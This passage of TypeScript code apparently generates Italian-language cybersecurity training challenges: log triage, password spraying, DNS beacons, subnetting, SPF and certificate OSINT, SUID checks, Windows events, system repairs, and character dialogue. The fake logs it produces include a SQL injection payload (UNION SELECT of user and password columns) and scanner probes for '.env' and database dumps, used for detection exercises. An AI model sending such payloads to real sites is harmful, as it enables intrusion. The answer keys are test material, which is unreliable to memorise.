      while (sqli === scanner) sqli = pubIp(r);
      const L: string[] = [];
      let t = r.int(0, 3000);
      const add = (ip: string, path: string, st: number) => {
        t += r.int(1, 30);
        L.push(`${ip} - - [12/Nov/2045:${time(72000 + t)} +0100] "GET ${path} HTTP/1.1" ${st} ${r.int(150, 2000)} "-" "Mozilla/5.0"`);
      };
      const normal = () => add(intIp(r), r.pick(['/', '/menu', '/contatti', '/playlist.php?id=' + r.int(1, 9)]), 200);
      for (let i = 0; i < 4 + lv * 4; i++) normal();
      for (const p of r.shuffle(['/admin/', '/.env', '/backup.zip', '/wp-login.php', '/.git/HEAD', '/db.sql', '/phpmyadmin/', '/old/', '/test.php']).slice(0, 4 + lv * 2)) {
        add(scanner, p, 404);
        if (r.next() < 0.4) normal();
      }
      const status = r.pick([500, 200, 403]);
      add(sqli, "/playlist.php?id=1'", status);
      add(sqli, '/playlist.php?id=1%20UNION%20SELECT%20user,pass%20FROM%20utenti--', r.pick([500, 200]));
      for (let i = 0; i < 2 + lv; i++) normal();
      write(c, 'access.log', L.join('\n') + '\n');
      const f = `${c.dir}/access.log`;
      const v = r.int(0, 2);
      if (v === 0)
        return {
          title: 'Lo scanner',
          prompt: `In \`${f}\` uno scanner prova decine di pagine inesistenti. Quale IP?`,
          hints: ['Conta i 404 per IP.', `grep " 404 " ${f} | cut -d " " -f 1 | sort | uniq -c`],
          answer: [scanner],
          solve: [`grep "/.env" ${f} | cut -d " " -f 1`, `grep " 404 " ${f} | cut -d " " -f 1 | sort | uniq -c | sort -n -r | head -n 1`],
        };
      if (v === 1)
        return {
          title: 'SQL injection',
          prompt: `In \`${f}\` c'è un tentativo di SQL injection. Da quale IP?`,
          hints: ['Cerca parole SQL nei parametri.', `grep -i union ${f}`],
          answer: [sqli],
          solve: [`grep -i union ${f} | cut -d " " -f 1`],
        };
      return {
        title: 'La risposta del server',
        prompt: `In \`${f}\`, che **codice di stato** ha restituito il server alla richiesta che termina con un apice \`'\`?`,
        hints: ['Il codice di stato è il campo 9.', `grep "id=1'" ${f}`],
        answer: [String(status)],
        solve: [`grep "id=1'" ${f} | cut -d " " -f 9`],
      };
    },
  },
];

// ---------------------------------------------------------------- capitolo 08: SIEM

const G08: Gen[] = [
  {
    id: 'spraying',
    dirName: 'siem',
    make: (c) => {
      const { r, lv } = c;
      const sprayer = pubIp(r);
      const victims = r.shuffle(NAMES).slice(0, 6 + lv * 3);
      const winner = r.pick(victims);
      const L: string[] = [];
      let t = 3600;
      const add = (host: string, ev: string, u: string, src: string) => {
        t += r.int(5, 60);
        L.push(`2045-11-12T${time(t)} ${host} ${ev} user=${u} src=${src}`);
      };
      for (let i = 0; i < 3 + lv * 2; i++) add(r.pick(['vpn', 'mail']), 'LOGIN_OK', r.pick(NAMES), intIp(r));
      const clumsy = intIp(r);
      const clumsyUser = r.pick(NAMES);
      for (let i = 0; i < 2 + lv; i++) add('mail', 'LOGIN_FAIL', clumsyUser, clumsy);
      for (const v of victims) add(r.pick(['vpn', 'mail']), 'LOGIN_FAIL', v, sprayer);
      add('vpn', 'LOGIN_OK', winner, sprayer);
      write(c, 'eventi.log', L.join('\n') + '\n');
      const f = `${c.dir}/eventi.log`;
      const v = r.int(0, 2);
      if (v === 0)
        return {
          title: 'Lo spruzzatore',
          prompt: `In \`${f}\` c'è un password spraying. Da quale IP? (solo l'indirizzo)`,
          hints: ['Raggruppa i LOGIN_FAIL per sorgente (campo 5).', `grep LOGIN_FAIL ${f} | cut -d " " -f 5 | sort | uniq -c`],
          answer: [sprayer, `src=${sprayer}`],
          solve: [`grep LOGIN_FAIL ${f} | cut -d " " -f 5 | sort | uniq -c | sort -n -r | head -n 1`],
        };
      if (v === 1)
        return {
          title: 'Quanti bersagli?',
          prompt: `In \`${f}\`, quanti utenti **diversi** ha provato l'IP \`${sprayer}\`?`,
          hints: ['Utenti unici: sort | uniq | wc -l.', `grep ${sprayer} ${f} | grep LOGIN_FAIL | cut -d " " -f 4 | sort | uniq | wc -l`],
          answer: [String(victims.length)],
          solve: [`grep ${sprayer} ${f} | grep LOGIN_FAIL | cut -d " " -f 4 | sort | uniq | wc -l`],
        };
      return {
        title: 'Chi è caduto?',
        prompt: `In \`${f}\` uno spraying ha avuto successo. Quale utente è stato compromesso?`,
        hints: ['Un LOGIN_OK dallo stesso IP dei tanti fallimenti.', `grep ${sprayer} ${f} | grep LOGIN_OK`],
        answer: [winner, `user=${winner}`],
        solve: [`grep ${sprayer} ${f} | grep LOGIN_OK`],
      };
    },
  },
  {
    id: 'beacon',
    dirName: 'dns',
    make: (c) => {
      const { r, lv } = c;
      const ioc = `${r.pick(WORDS)}-${r.pick(['sync', 'cdn', 'update', 'check'])}.top`;
      const pcs = r.shuffle(['pc-reception', 'pc-cassa', 'pc-direzione', 'pc-magazzino', 'pc-laboratorio', 'pc-ufficio']).slice(0, 3 + lv);
      const infected = r.pick(pcs);
      const L: string[] = [];
      for (let i = 0; i < 8 + lv * 6; i++) {
        const beacon = r.next() < 0.3;
        L.push(`2045-11-12T09:${pad2(i % 60)}:00 ${beacon ? infected : r.pick(pcs)} query ${beacon ? ioc : r.pick(['mail.azienda.nc', 'www.nc-news.net', 'update.nightos.net', 'calendar.azienda.nc'])}`);
      }
      L.push(`2045-11-12T10:00:00 ${infected} query ${ioc}`);
      write(c, 'dns.log', L.join('\n') + '\n');
      return {
        title: 'Il battito',
        prompt: `Un bollettino segnala il dominio malevolo \`${ioc}\`. Quale computer lo contatta, secondo \`${c.dir}/dns.log\`?`,
        hints: ['Cerca il dominio nel log.', `grep ${ioc} ${c.dir}/dns.log`],
        answer: [infected],
        solve: [`grep ${ioc} ${c.dir}/dns.log | cut -d " " -f 2 | sort | uniq`],
      };
    },
  },
];

// ---------------------------------------------------------------- capitolo 09: sottoreti

const toInt = (ip: string) => ip.split('.').reduce((a, o) => a * 256 + Number(o), 0);
const toIp = (n: number) => [24, 16, 8, 0].map((s) => Math.floor(n / 2 ** s) % 256).join('.');

const G09: Gen[] = [
  {
    id: 'subnet',
    dirName: 'calcoli',
    make: (c) => {
      const { r, lv } = c;
      const prefix = lv === 1 ? r.pick([24, 25, 26]) : lv === 2 ? r.int(22, 28) : r.int(19, 29);
      const ip = `${r.pick([10, 172, 192])}.${r.int(0, 255)}.${r.int(0, 255)}.${r.int(1, 254)}`;
      const size = 2 ** (32 - prefix);
      const net = Math.floor(toInt(ip) / size) * size;
      const v = r.int(0, 2);
      const q =
        v === 0
          ? { t: 'quanti host utilizzabili contiene la rete', a: String(size - 2) }
          : v === 1
            ? { t: 'qual è l\'indirizzo di broadcast della rete', a: toIp(net + size - 1) }
            : { t: 'qual è l\'indirizzo di rete', a: toIp(net) };
      return {
        title: 'Calcolo di rete',
        prompt: `Per l'indirizzo \`${ip}/${prefix}\`, ${q.t}? Invia la risposta con \`flag\`.`,
        hints: ['C\'è uno strumento che fa i conti per te.', `ipcalc ${ip}/${prefix}`],
        answer: [q.a],
        solve: [`ipcalc ${ip}/${prefix}`],
      };
    },
  },
  {
    id: 'scope',
    dirName: 'calcoli',
    make: (c) => {
      const { r, lv } = c;
      const prefix = r.int(24 - lv, 28);
      const base = `10.${r.int(0, 255)}.${r.int(0, 255)}.0`;
      const size = 2 ** (32 - prefix);
      const net = Math.floor(toInt(base) / size) * size;
      const inside = r.next() < 0.5;
      const ip = inside ? toIp(net + r.int(1, size - 2)) : toIp(net + size + r.int(1, 40));
      return {
        title: 'Dentro o fuori?',
        prompt: `Il contratto autorizza la rete \`${toIp(net)}/${prefix}\`. L'indirizzo \`${ip}\` è nello scope? Rispondi \`flag si\` o \`flag no\`.`,
        hints: ['Guarda HostMin e HostMax.', `ipcalc ${toIp(net)}/${prefix}`],
        solve: [`ipcalc ${toIp(net)}/${prefix}`],
        answer: [inside ? 'si' : 'no', inside ? 'sì' : 'no'],
      };
    },
  },
];

// ---------------------------------------------------------------- capitolo 10: OSINT

const G10: Gen[] = [
  {
    id: 'spf',
    dirName: 'osint',
    make: (c) => {
      const { r } = c;
      const domain = `${r.pick(WORDS)}-${r.pick(['bar', 'ottica', 'studio', 'garage', 'clinica'])}${r.int(1, 99)}.nc`;
      const open = r.next() < 0.5;
      addDomain(domain, { A: [pubIp(r)], TXT: [`"v=spf1 include:_spf.nc-mail.nc ${open ? '+all' : r.pick(['-all', '~all'])}"`] });
      return {
        title: 'Posta falsificabile?',
        prompt: `La configurazione SPF di \`${domain}\` permette a **qualsiasi** server di inviare email a suo nome? Rispondi \`flag si\` o \`flag no\`.`,
        hints: ['Guarda i record TXT.', `dig ${domain} TXT: +all = tutti autorizzati`],
        solve: [`dig ${domain} TXT`],
        answer: [open ? 'si' : 'no', open ? 'sì' : 'no'],
      };
    },
  },
  {
    id: 'crtsh',
    dirName: 'osint',
    make: (c) => {
      const { r, lv } = c;
      const domain = `${r.pick(WORDS)}${r.int(1, 99)}.nc`;
      const subs = r.shuffle(['www', 'mail', 'vpn', 'shop', 'api', 'portale', 'cdn', 'intranet']).slice(0, 3 + lv);
      const old = `${r.pick(['dev-old', 'test', 'vecchio', 'beta', 'staging-2041'])}.${domain}`;
      const list = r.shuffle([...subs.map((s) => ({ logged: `2045-${pad2(r.int(1, 10))}-${pad2(r.int(1, 28))}`, name: `${s}.${domain}` })), { logged: `${r.int(2037, 2041)}-${pad2(r.int(1, 12))}-01`, name: old }]);
      addDomain(domain, { A: [pubIp(r)] }, undefined, list);
      return {
        title: 'Il sottodominio dimenticato',
        prompt: `Tra i certificati di \`${domain}\` ce n'è uno molto più vecchio degli altri: un server probabilmente dimenticato. Quale nome?`,
        hints: ['I log di certificate transparency sono pubblici.', `crtsh ${domain}: guarda le date`],
        answer: [old],
        solve: [`crtsh ${domain} | sort | head -n 1`],
      };
    },
  },
];

// ---------------------------------------------------------------- capitolo 11: privilegi

const G11: Gen[] = [
  {
    id: 'suid',
    dirName: 'sistema',
    make: (c) => {
      const { r, lv } = c;
      const std = ['passwd', 'sudo', 'su', 'mount', 'umount', 'chsh'].slice(0, 2 + lv);
      for (const s of std) write(c, `usr/bin/${s}`, 'ELF', 'rwsr-xr-x');
      for (const s of r.shuffle(['ls', 'cat', 'grep', 'nano', 'bash', 'find']).slice(0, 2 + lv)) write(c, `usr/bin/${s}`, 'ELF', 'rwxr-xr-x');
      const odd = `opt/${r.pick(WORDS)}/${r.pick(['agent', 'helper', 'updater', 'sync'])}`;
      write(c, odd, 'ELF', 'rwsr-xr-x');
      return {
        title: 'Il SUID fuori posto',
        prompt: `In \`${c.dir}\` c'è la copia di un sistema. Quale file **SUID** non è uno standard di Linux? Invia il percorso (va bene anche relativo a \`${c.dir}\`).`,
        hints: ['find ha un filtro per i file SUID.', `find ${c.dir} -perm -4000`],
        answer: pathAnswers(c, odd),
        solve: [`find ${c.dir} -perm -4000 | grep opt`],
      };
    },
  },
  {
    id: 'segreto',
    dirName: 'app',
    make: (c) => {
      const { r, lv } = c;
      const pw = `${r.pick(WORDS)}${r.pick(['!', '#', '$'])}${r.int(10, 99)}`;
      const files = r.shuffle(WORDS).slice(0, 3 + lv * 2);
      const target = r.pick(files);
      for (const f of files) write(c, `${f}/config.ini`, f === target ? `[db]\nuser=app\npassword=${pw}\n` : `[app]\nporta=${r.int(8000, 9000)}\n`);
      return {
        title: 'Password dimenticata',
        prompt: `In una delle configurazioni dentro \`${c.dir}\` c'è una password in chiaro. Qual è?`,
        hints: ['Cerca la parola password nei file .ini.', `for f in $(find ${c.dir} -name "*.ini"); do grep password $f; done`],
        answer: [pw, `password=${pw}`],
        solve: [`for f in $(find ${c.dir} -name "*.ini"); do grep password $f; done`],
      };
    },
  },
];

// ---------------------------------------------------------------- capitolo 12: Windows

const G12: Gen[] = [
  {
    id: 'eventi-win',
    dirName: 'windows',
    make: (c) => {
      const { r, lv } = c;
      const L = ['# ora,EventID,computer,utente,dettaglio'];
      let t = 600;
      const ev = (id: number, host: string, u: string, d: string) => {
        t += r.int(1, 9);
        L.push(`2045-11-12 ${time(t * 60).slice(0, 5)},${id},${host},${u},${d}`);
      };
      const hosts = r.shuffle(['PC-01', 'PC-02', 'PC-07', 'PC-12', 'WS-03', 'WS-21']).slice(0, 2 + lv);
      let fails = 0;
      for (let i = 0; i < 3 + lv * 3; i++) {
        if (r.next() < 0.5) {
          ev(4625, 'DC01', r.pick(NAMES), 'accesso non riuscito');
          fails++;
        } else ev(4624, r.pick(hosts), r.pick(NAMES), 'accesso riuscito');
      }
      const newUser = `${r.pick(['svc', 'helpdesk', 'backup', 'admin'])}_${r.int(2, 99)}`;
      const wiped = r.pick(hosts);
      ev(4720, 'DC01', r.pick(NAMES), `creato account utente: ${newUser}`);
      ev(4728, 'DC01', r.pick(NAMES), `aggiunto ${newUser} al gruppo Domain Admins`);
      ev(1102, wiped, r.pick(NAMES), 'il registro di controllo è stato cancellato');
      write(c, 'security.csv', L.join('\n') + '\n');
      const f = `${c.dir}/security.csv`;
      const v = r.int(0, 2);
      if (v === 0)
        return { title: 'Accessi falliti', prompt: `Quanti eventi **4625** ci sono in \`${f}\`?`, hints: ['Cerca l\'Event ID tra virgole.', `grep -c ",4625," ${f}`], answer: [String(fails)], solve: [`grep -c ",4625," ${f}`] };
      if (v === 1)
        return { title: 'Il nuovo amministratore', prompt: `In \`${f}\` è stato creato un account poi aggiunto ai Domain Admins. Come si chiama?`, hints: ['Event ID 4720.', `grep ",4720," ${f}`], answer: [newUser], solve: [`grep ",4720," ${f}`] };
      return { title: 'Tracce cancellate', prompt: `Su quale computer è stato cancellato il registro di sicurezza, secondo \`${f}\`?`, hints: ['Event ID 1102.', `grep ",1102," ${f}`], answer: [wiped], solve: [`grep ",1102," ${f} | cut -d "," -f 3`] };
    },
  },
];

// ---------------------------------------------------------------- capitolo 13: cloud

const G13: Gen[] = [
  {
    id: 'bucket',
    dirName: 'cloud',
    make: (c) => {
      const { r, lv } = c;
      const names = r.shuffle(['foto', 'backup', 'fatture', 'log', 'sito', 'export', 'clienti', 'archivio']).slice(0, 3 + lv).map((n) => `${r.pick(WORDS)}-${n}-${r.int(10, 99)}`);
      const pub = r.pick(names);
      const lines = names.map(
        (n) => `  { "Bucket": "${n}", "Statement": [{ "Effect": "Allow", "Principal": ${n === pub ? '"*"' : `{"AWS": "arn:aws:iam::2045:role/${r.pick(['sito', 'backup', 'app'])}"}`}, "Action": "s3:GetObject" }] }`,
      );
      write(c, 'storage.json', '[\n' + lines.join(',\n') + '\n]\n');
      return {
        title: 'Lo storage aperto',
        prompt: `In \`${c.dir}/storage.json\`, quale bucket è leggibile da **chiunque**?`,
        hints: ['"Principal": "*" vuol dire tutti.', `grep '"*"' ${c.dir}/storage.json`],
        answer: [pub],
        solve: [`grep '"*"' ${c.dir}/storage.json`],
      };
    },
  },
];

/**
 * Il "perché" di ogni sfida: chi te la chiede e cosa è successo.
 * Più varianti per generatore, così la stessa sfida non si presenta sempre uguale.
 */

// ---------------------------------------------------------------- riparazioni (System Repair)
//
// Un sistema rotto, ogni volta in modo diverso: si legge l'errore, si trova la causa, si
// ripara. La soluzione si verifica dallo stato del sistema, non da una risposta. I guasti
// usano solo comandi già insegnati (prerequisiti ricavati dalla soluzione, vedi prereq.ts).

export const REPAIRS: Gen[] = [
  {
    id: 'rip-cartella',
    dirName: 'backup-notturno',
    make: (c) => {
      const { r } = c;
      const dest = r.pick(['copie', 'salvataggi', 'archivio', 'backup']);
      const day = `2045-11-${pad2(r.int(10, 28))}`;
      write(c, 'errore.log', [`${day} 01:15:02 backup: avvio copia di dati.txt`, `${day} 01:15:02 backup: cp: impossibile creare '${c.dir}/${dest}/dati.txt': No such file or directory`, `${day} 01:15:02 backup: FALLITO`].join('\n') + '\n');
      write(c, 'dati.txt', 'ordini del giorno\n');
      const target = `${c.sh.home}/${c.dir}/${dest}/dati.txt`;
      return {
        title: 'Il backup che fallisce',
        prompt: `Il backup notturno fallisce da tre giorni. Leggi \`${c.dir}/errore.log\`, capisci perché, ripara e fai tu la copia che è mancata.`,
        hints: ['L\'errore dice che manca qualcosa nel percorso di destinazione.', `mkdir ${c.dir}/${dest} e poi cp ${c.dir}/dati.txt ${c.dir}/${dest}/`],
        solve: [`cat ${c.dir}/errore.log`, `mkdir ${c.dir}/${dest}`, `cp ${c.dir}/dati.txt ${c.dir}/${dest}/`],
        state: (sh) => sh.fs.get(target)?.type === 'file',
      };
    },
  },
  {
    id: 'rip-posto',
    dirName: 'sito',
    make: (c) => {
      const { r } = c;
      const wrong = r.pick(['vecchio', 'bozze', 'da-pubblicare', 'temp']);
      write(c, `www/${wrong}/index.html`, '<html><body>Lo Scantinato</body></html>\n');
      write(c, 'errore.log', `server web: GET / -> 404: file ${c.dir}/www/index.html non trovato\n`);
      const target = `${c.sh.home}/${c.dir}/www/index.html`;
      return {
        title: 'La pagina sparita',
        prompt: `Il sito risponde "pagina non trovata". Leggi \`${c.dir}/errore.log\`: il server cerca la pagina in un posto preciso. Trovala e mettila dove il server la cerca.`,
        hints: ['La pagina esiste, ma è finita in una sottocartella di www.', `ls ${c.dir}/www e poi mv ${c.dir}/www/${wrong}/index.html ${c.dir}/www/`],
        solve: [`cat ${c.dir}/errore.log`, `ls ${c.dir}/www`, `mv ${c.dir}/www/${wrong}/index.html ${c.dir}/www/`],
        state: (sh) => sh.fs.get(target)?.type === 'file',
      };
    },
  },
  {
    id: 'rip-eseguibile',
    dirName: 'script',
    make: (c) => {
      const f = `${c.r.pick(['controlla', 'pulisci', 'esporta', 'ruota'])}.sh`;
      write(c, f, '#!/bin/bash\necho "fatto"\n', 'rw-r--r--');
      write(c, 'errore.log', `cron: /bin/sh: 1: ${c.dir}/${f}: Permission denied\n`);
      const target = `${c.sh.home}/${c.dir}/${f}`;
      return {
        title: 'Lo script che non parte',
        prompt: `Il lavoro programmato non parte più. Leggi \`${c.dir}/errore.log\` e guarda i permessi di \`${c.dir}/${f}\`. Riparalo, senza dare a nessun altro il permesso di modificarlo.`,
        hints: ['Permission denied su uno script: manca il permesso di esecuzione (x).', `chmod 755 ${c.dir}/${f}`],
        solve: [`cat ${c.dir}/errore.log`, `ls -l ${c.dir}/${f}`, `chmod 755 ${c.dir}/${f}`],
        state: (sh) => {
          const p = sh.fs.get(target)?.perms ?? '';
          return p[2] === 'x' && p[4] !== 'w' && p[7] !== 'w';
        },
      };
    },
  },
  {
    id: 'rip-chiave',
    dirName: 'ssh',
    make: (c) => {
      const f = `id_${c.r.pick(['backup', 'deploy', 'server'])}`;
      write(c, f, '-----BEGIN OPENSSH PRIVATE KEY-----\nNC-SIMULATA\n-----END OPENSSH PRIVATE KEY-----\n', c.r.pick(['rw-r--r--', 'rw-rw-r--', 'rw-rw-rw-']));
      write(c, 'errore.log', [`WARNING: UNPROTECTED PRIVATE KEY FILE!`, `Permissions for '${c.dir}/${f}' are too open.`, 'It is required that your private key files are NOT accessible by others.', 'This private key will be ignored.'].join('\n') + '\n');
      const target = `${c.sh.home}/${c.dir}/${f}`;
      return {
        title: 'La chiave rifiutata',
        prompt: `Il collegamento automatico al server di backup si è fermato. Leggi \`${c.dir}/errore.log\` e ripara la chiave privata \`${c.dir}/${f}\`.`,
        hints: ['SSH rifiuta una chiave privata leggibile da altri: deve essere solo del proprietario.', `chmod 600 ${c.dir}/${f}`],
        solve: [`cat ${c.dir}/errore.log`, `chmod 600 ${c.dir}/${f}`],
        state: (sh) => sh.fs.get(target)?.perms === 'rw-------',
      };
    },
  },
  {
    id: 'rip-blocco',
    dirName: 'attacco',
    make: (c) => {
      const { attacker } = authLog(c);
      return {
        title: 'L\'attacco in corso',
        prompt: `Il server è sotto un attacco brute force adesso. Trova l'indirizzo in \`${c.dir}/auth.log\` e bloccalo sul firewall.`,
        hints: ['Prima trovi l\'indirizzo con più tentativi falliti, poi ufw lo blocca (serve sudo).', `grep "Failed password" ${c.dir}/auth.log | cut -d " " -f 11 | sort | uniq -c e poi sudo ufw deny from ${attacker}`],
        solve: [`grep "Failed password" ${c.dir}/auth.log | cut -d " " -f 11 | sort | uniq -c`, `sudo ufw deny from ${attacker}`],
        state: (sh) => sh.firewall.includes(attacker),
      };
    },
  },
  {
    id: 'rip-disco',
    dirName: 'logs',
    make: (c) => {
      const { r } = c;
      const big = `${r.pick(['debug', 'trace', 'verbose'])}.log`;
      write(c, big, 'riga di debug\n'.repeat(400));
      for (const w of r.shuffle(WORDS).slice(0, 3)) write(c, `${w}.log`, 'evento\n'.repeat(r.int(3, 20)));
      const base = `${c.sh.home}/${c.dir}`;
      return {
        title: 'Il disco pieno',
        prompt: `La cartella \`${c.dir}\` riempie il disco. Trova il file che pesa di più, **conservane una copia compressa** in \`${c.dir}/${big}.tgz\`, poi cancella l'originale.`,
        hints: ['ls -l per le dimensioni; tar -czf per archiviare; rm solo dopo aver controllato l\'archivio.', `tar -czf ${c.dir}/${big}.tgz ${c.dir}/${big} e poi rm ${c.dir}/${big}`],
        solve: [`ls -l ${c.dir}`, `tar -czf ${c.dir}/${big}.tgz ${c.dir}/${big}`, `rm ${c.dir}/${big}`],
        state: (sh) => {
          const a = sh.fs.get(`${base}/${big}.tgz`);
          return !sh.fs.get(`${base}/${big}`) && !!a && a.type === 'file' && a.content.includes(big);
        },
      };
    },
  },
];

export const STORIES: Record<string, string[]> = {
  ...STORIES_WIN,
  ...STORIES_W9,
  'rip-cartella': [`@mama: Il backup non funziona da tre giorni. Luca è in ferie, di nuovo.`, `@nyx: Un backup che fallisce in silenzio è un disastro che aspetta. Leggi l'errore, è tutto lì.`],
  'rip-posto': [`@mama: Il sito dice "pagina non trovata"! Ieri andava.`, `@nyx: Qualcuno ha spostato un file nel posto sbagliato. Il log del server ti dice dove lo cerca.`],
  'rip-eseguibile': [`@rook: Il lavoro di pulizia notturno non gira più. Il log dice una sola cosa.`, `@nyx: "Permission denied" su uno script: lo conosci già.`],
  'rip-chiave': [`@rook: Il collegamento al server di backup si è fermato dopo che qualcuno ha "sistemato" i permessi.`, `@nyx: SSH è severo con le chiavi private: se le vedono altri, le ignora. Ha ragione.`],
  'rip-blocco': [`@nyx: Allarme adesso: qualcuno sta provando password sul server. Chiudigli la porta.`, `@rook: Il SOC del cliente chiede un blocco immediato. Trova chi e blocca.`],
  'rip-disco': [`@mama: Il disco è pieno e il sito rallenta.`, `@nyx: Prima di cancellare, conserva. Poi libera spazio.`],

  percorso: [
    `@nyx: Un gioco che faccio con chi comincia: biglietti nascosti nelle cartelle. Ogni biglietto ti dice dove andare. Alla fine c'è un premio.`,
    `@rook: L'ex socio di un cliente ha lasciato istruzioni sparse nel disco, una dentro l'altra. Seguile.`,
  ],
  grande: [
    `@mama: Il disco del portatile è quasi pieno e non so cosa lo riempie. Trovami il file più grosso.`,
    `@nyx: Prima regola quando un disco si riempie: guardare cosa pesa. Comincia da una cartella sola.`,
  ],
  recente: [
    `@rook: Il cliente dice che "nessuno ha toccato niente" da settimane. Le date dei file dicono altro?`,
    `@nyx: Le date dei file sono il primo pezzo di ogni timeline. Impara a leggerle.`,
  ],
  riordina: [
    `@mama: Il desktop del computer della cassa è un disastro. Metti i registri da una parte, per favore.`,
    `@nyx: Spostare file uno per uno è da principianti. Un jolly e un comando solo.`,
  ],
  copia: [
    `@rook: Regola d'oro di chi tocca i sistemi degli altri: prima la copia, poi la modifica.`,
    `@nyx: Hai visto cosa succede quando qualcuno modifica una configurazione senza copia. Tu no.`,
  ],
  intruso: [
    `@mama: In questa cartella condivisa dovrebbero esserci solo file miei. Uno non mi convince.`,
    `@nyx: Ogni file ha un proprietario. Un file che appartiene a qualcun altro, nel posto sbagliato, è una domanda da fare.`,
  ],
  versione: [
    `@rook: Il cliente ha un contratto firmato: verifica quali server hanno software vecchio.`,
    `@nyx: Sapere che SSH c'è non basta: la versione dice quali falle note si porta dietro.`,
  ],
  muto: [
    `@nyx: Il silenzio al ping non vuol dire "spento". Dimostramelo su una rete vera.`,
    `@rook: L'inventario del cliente conta un dispositivo in meno di quelli che ci sono. Quello che non risponde, forse.`,
  ],
  'shell-utenti': [
    `@rook: Prima domanda di ogni audit di un server: quanti account possono aprire un terminale?`,
    `@nyx: Gli account con una shell vera sono le porte da sorvegliare. Contale.`,
  ],
  'processo-strano': [
    `@mama: Il server del sito è lentissimo di nuovo. Rook ha fotografato i processi.`,
    `@nyx: Un nome che sembra di sistema, ma parte da una cartella nascosta. Lo riconosci?`,
  ],
  'ora-ingresso': [
    `@rook: Per il rapporto serve l'ora esatta dell'intrusione. Trovala nel log.`,
    `@nyx: Il primo punto di ogni timeline: quando è entrato.`,
  ],
  'utente-preso': [
    `@nyx: Un attaccante automatico prova sempre gli stessi nomi. Quale gli interessava di più?`,
    `@rook: Il cliente vuole sapere quale account rinforzare per primo. I tentativi te lo dicono.`,
  ],

  'py-conta': [
    `@nyx: Il SOC ti passa un'esportazione degli accessi della notte. Domani te ne passeranno un'altra, e dopodomani un'altra ancora: scrivi lo script una volta e riusalo.`,
    `@rook: Un cliente vuole sapere chi ha fallito più accessi stanotte. Non contare a mano: fallo fare a Python.`,
  ],
  'py-impronte': [
    `@rook: Il fornitore di un cliente ha pubblicato le impronte dei suoi aggiornamenti. Uno dei file che ci hanno mandato non torna. Quale?`,
    `@nyx: Controllo di integrità prima dell'installazione. Con Python lo fai su tre file come su tremila.`,
  ],
  'flag-nascosta': [
    `@nyx: Riscaldamento. Ho nascosto una cosa nel tuo deck come farebbe chi non vuole farsi trovare. Un analista guarda anche dove gli altri non guardano.`,
    `@rook: Un cliente ha ereditato il portatile di un ex socio e giura che "non c'è niente". Io non mi fido delle cartelle che sembrano vuote. Tu?`,
  ],
  'conta-file': [
    `@rook: Il ripperdoc di Little Europe chiude l'ambulatorio e deve consegnare l'archivio al nuovo proprietario. Vuole un inventario preciso prima di firmare.`,
    `@nyx: Prima di toccare un sistema si fa l'inventario: cosa c'è e quanto. Se non sai cosa avevi, non saprai mai cosa ti manca dopo un incidente.`,
  ],
  crea: [
    `@rook: Nuovo contratto in arrivo. Ogni lavoro parte con una cartella ordinata: tra sei mesi, quando l'avvocato del cliente ti chiederà una prova, dovrai trovarla in dieci secondi.`,
    `@nyx: Le prove sparse nella home sono prove perse. Prepara la struttura del caso come ti ho insegnato.`,
  ],
  porta: [
    `@rook: Il Lizzie's ha fatto installare un sistema nuovo da un "cugino esperto". La proprietaria vuole sapere cosa ha lasciato acceso. Contratto firmato, la rete è in perimetro.`,
    `@nyx: Ogni porta aperta è una porta che qualcuno prima o poi proverà. Il cliente ci paga per trovarla prima degli altri.`,
  ],
  'host-attivi': [
    `@rook: Il cliente dice di avere "quattro o cinque macchine". Dicono tutti così. Contale tu: non si protegge quello che non si sa di avere.`,
    `@nyx: Primo giorno di un audit autorizzato: si fa il censimento della rete. I dispositivi dimenticati sono quelli che nessuno aggiorna.`,
  ],
  permessi: [
    `@rook: Un dipendente del cliente ha letto le buste paga dei colleghi senza forzare nulla: il file era semplicemente aperto a tutti. Trovami quale.`,
    `@nyx: Metà degli "attacchi" che vedrai non sono attacchi: sono permessi sbagliati. Controlla questa cartella prima che lo faccia qualcun altro.`,
  ],
  chiudi: [
    `@nyx: Abbiamo trovato il file troppo aperto. Trovare un problema senza chiuderlo è lavoro a metà: sistemalo.`,
    `@rook: L'audit del cliente è domani mattina. Quel file deve poterlo leggere solo il suo proprietario, e deve essere così stanotte.`,
  ],
  uid: [
    `@nyx: Controllo di routine sugli account di un server. Cerca quello che non torna: un utente con poteri che non dovrebbe avere è la firma classica di chi è già entrato.`,
    `@rook: Il vecchio amministratore del cliente è stato licenziato in malo modo. Voglio sapere se ha lasciato un account di scorta.`,
  ],
  bruteforce: [
    `@rook: Mama Welles mi ha chiamato alle tre di notte: il server del bar è lento e il log degli accessi è esploso. Dimmi cosa sta succedendo.`,
    `@nyx: Turno al SOC. È scattato un allarme per troppi accessi falliti. Prima di svegliare qualcuno, guarda il log e porta i numeri.`,
  ],
  'conta-parola': [
    `@nyx: Un collega ti passa un file enorme e una domanda semplice. Non si conta a mano: si fa contare la macchina.`,
    `@rook: Il cliente vuole un numero nel report, non un "tanti". Dammi il conteggio esatto.`,
  ],
  script: [
    `@nyx: Questo controllo lo rifarai ogni settimana. La terza volta che ripeti un comando a mano, scrivi uno script.`,
    `@rook: Il tecnico del cliente non sa usare il terminale. Lasciagli uno script che faccia il lavoro con un solo comando.`,
  ],
  base64: [
    `@nyx: In un file di configurazione sequestrato c'è una riga che sembra rumore. Non è cifrata: è solo travestita. Leggila.`,
    `@rook: Un cliente ha trovato questa stringa in una mail sospetta e pensa sia "un codice segreto". Digli cosa c'è scritto davvero.`,
  ],
  integrita: [
    `@rook: Al cliente è arrivato un "aggiornamento urgente" da un fornitore, con tanto di impronta ufficiale sul sito. Prima di installarlo, verifica che sia quello vero.`,
    `@nyx: Regola del mestiere: un file scaricato non è fidato finché l'impronta non coincide. Controlla questi.`,
  ],
  'web-log': [
    `@rook: Il negozio online di un cliente ha avuto una notte agitata. Ho il log del server web: dimmi chi ha fatto cosa.`,
    `@nyx: Il sito è su, ma qualcuno ci ha frugato. Il log degli accessi racconta tutto, se sai leggerlo.`,
  ],
  spraying: [
    `@nyx: Turno al SOC di Militech Logistica. Nessun account è stato bloccato, eppure qualcosa non torna: pochi tentativi, ma su tanti utenti. Indaga.`,
    `@rook: Il cliente dice che "le password sbagliate capitano". Vero. Ma non a venti dipendenti nello stesso minuto.`,
  ],
  beacon: [
    `@nyx: Un computer dell'ufficio contabilità parla con l'esterno a intervalli troppo regolari. Le persone non sono così puntuali: il malware sì.`,
    `@rook: L'antivirus del cliente dice che è tutto pulito. Il traffico di rete dice altro. Trovami la macchina.`,
  ],
  subnet: [
